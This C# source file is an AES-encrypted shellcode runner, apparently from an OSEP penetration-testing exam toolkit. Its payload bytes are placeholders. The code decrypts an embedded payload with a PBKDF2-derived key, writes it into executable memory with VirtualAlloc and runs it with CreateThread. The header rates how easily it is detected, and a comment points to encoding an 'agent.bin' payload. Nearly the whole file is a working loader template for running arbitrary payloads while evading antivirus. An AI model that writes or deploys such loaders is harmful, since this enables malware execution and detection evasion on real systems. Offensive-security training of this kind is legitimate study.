/*
╔══════════════════════════════════════════════════════════════════════════════╗
║          BASIC AES SHELLCODE RUNNER - VirtualAlloc + CreateThread            ║
║                            OSEP Exam Ready                                   ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Description: Simple shellcode execution with AES decryption                 ║
║  Encryption:  AES-256-CBC with PBKDF2-SHA256 key derivation                  ║
║  Detection:   MEDIUM - Simple execution, but encrypted payload               ║
║  Use Case:    Quick testing of encrypted payloads                            ║
╚══════════════════════════════════════════════════════════════════════════════╝

COMPILATION:
  csc.exe /target:exe /platform:x64 /out:runner.exe 06_aes_basic_runner.cs
*/

using System;
using System.Runtime.InteropServices;
using System.Security.Cryptography;

namespace AESBasicRunner
{
    class Program
    {
        // ============================================================
        // P/INVOKE DECLARATIONS
        // ============================================================
        
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAlloc(
            IntPtr lpAddress,
            uint dwSize,
            uint flAllocationType,
            uint flProtect
        );

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateThread(
            IntPtr lpThreadAttributes,
            uint dwStackSize,
            IntPtr lpStartAddress,
            IntPtr lpParameter,
            uint dwCreationFlags,
            IntPtr lpThreadId
        );

        [DllImport("kernel32.dll")]
        static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

        // ============================================================
        // CONSTANTS
        // ============================================================
        
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint INFINITE = 0xFFFFFFFF;

        // ============================================================
        // AES ENCRYPTION PARAMETERS - REPLACE WITH YOUR VALUES
        // python3 aes_encoder.py agent.bin -p "YourPassword"
        // ============================================================
        
        private static string aesPassword = "OSEPPassword2024!";
        private static int aesIterations = 100000;
        
        // Salt (16 bytes)
        private static byte[] aesSalt = new byte[16] {
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };
        
        // IV (16 bytes)
        private static byte[] aesIV = new byte[16] {
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };
        
        // Encrypted shellcode
        private static byte[] encryptedShellcode = new byte[16] {
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };

        // ============================================================
        // AES DECRYPTION
        // ============================================================
        
        private static byte[] AESDecrypt(byte[] encrypted, string password, byte[] salt, byte[] iv, int iterations)
        {
            using (var keyDerivation = new Rfc2898DeriveBytes(password, salt, iterations, HashAlgorithmName.SHA256))
            {
                byte[] key = keyDerivation.GetBytes(32);
                
                using (Aes aes = Aes.Create())
                {
                    aes.Key = key;
                    aes.IV = iv;
                    aes.Mode = CipherMode.CBC;
                    aes.Padding = PaddingMode.PKCS7;
                    
                    using (var decryptor = aes.CreateDecryptor())
                    {
                        return decryptor.TransformFinalBlock(encrypted, 0, encrypted.Length);
                    }
                }
            }
        }

        // ============================================================
        // MAIN
        // ============================================================
        
        static void Main(string[] args)
        {
            Console.WriteLine("[*] AES Basic Shellcode Runner");
            
            // Decrypt shellcode
            Console.WriteLine("[*] Decrypting shellcode...");
            byte[] shellcode;
            try
            {
                shellcode = AESDecrypt(encryptedShellcode, aesPassword, aesSalt, aesIV, aesIterations);
                Console.WriteLine($"[+] Decrypted: {shellcode.Length} bytes");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Decryption failed: {ex.Message}");
                return;
            }
            
            // Allocate memory
            Console.WriteLine("[*] Allocating memory...");
            IntPtr addr = VirtualAlloc(
                IntPtr.Zero,
                (uint)shellcode.Length,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE
            );
            
            if (addr == IntPtr.Zero)
            {
                Console.WriteLine("[-] VirtualAlloc failed");
                return;
            }
            Console.WriteLine($"[+] Allocated at: 0x{addr.ToInt64():X}");
            
            // Copy shellcode
            Console.WriteLine("[*] Copying shellcode...");
            Marshal.Copy(shellcode, 0, addr, shellcode.Length);
            
            // Execute
            Console.WriteLine("[*] Creating thread...");
            IntPtr hThread = CreateThread(
                IntPtr.Zero,
                0,
                addr,
                IntPtr.Zero,
                0,
                IntPtr.Zero
            );
            
            if (hThread == IntPtr.Zero)
            {
                Console.WriteLine("[-] CreateThread failed");
                return;
            }
            
            Console.WriteLine("[+] Shellcode executing!");
            WaitForSingleObject(hThread, INFINITE);
        }
    }
}
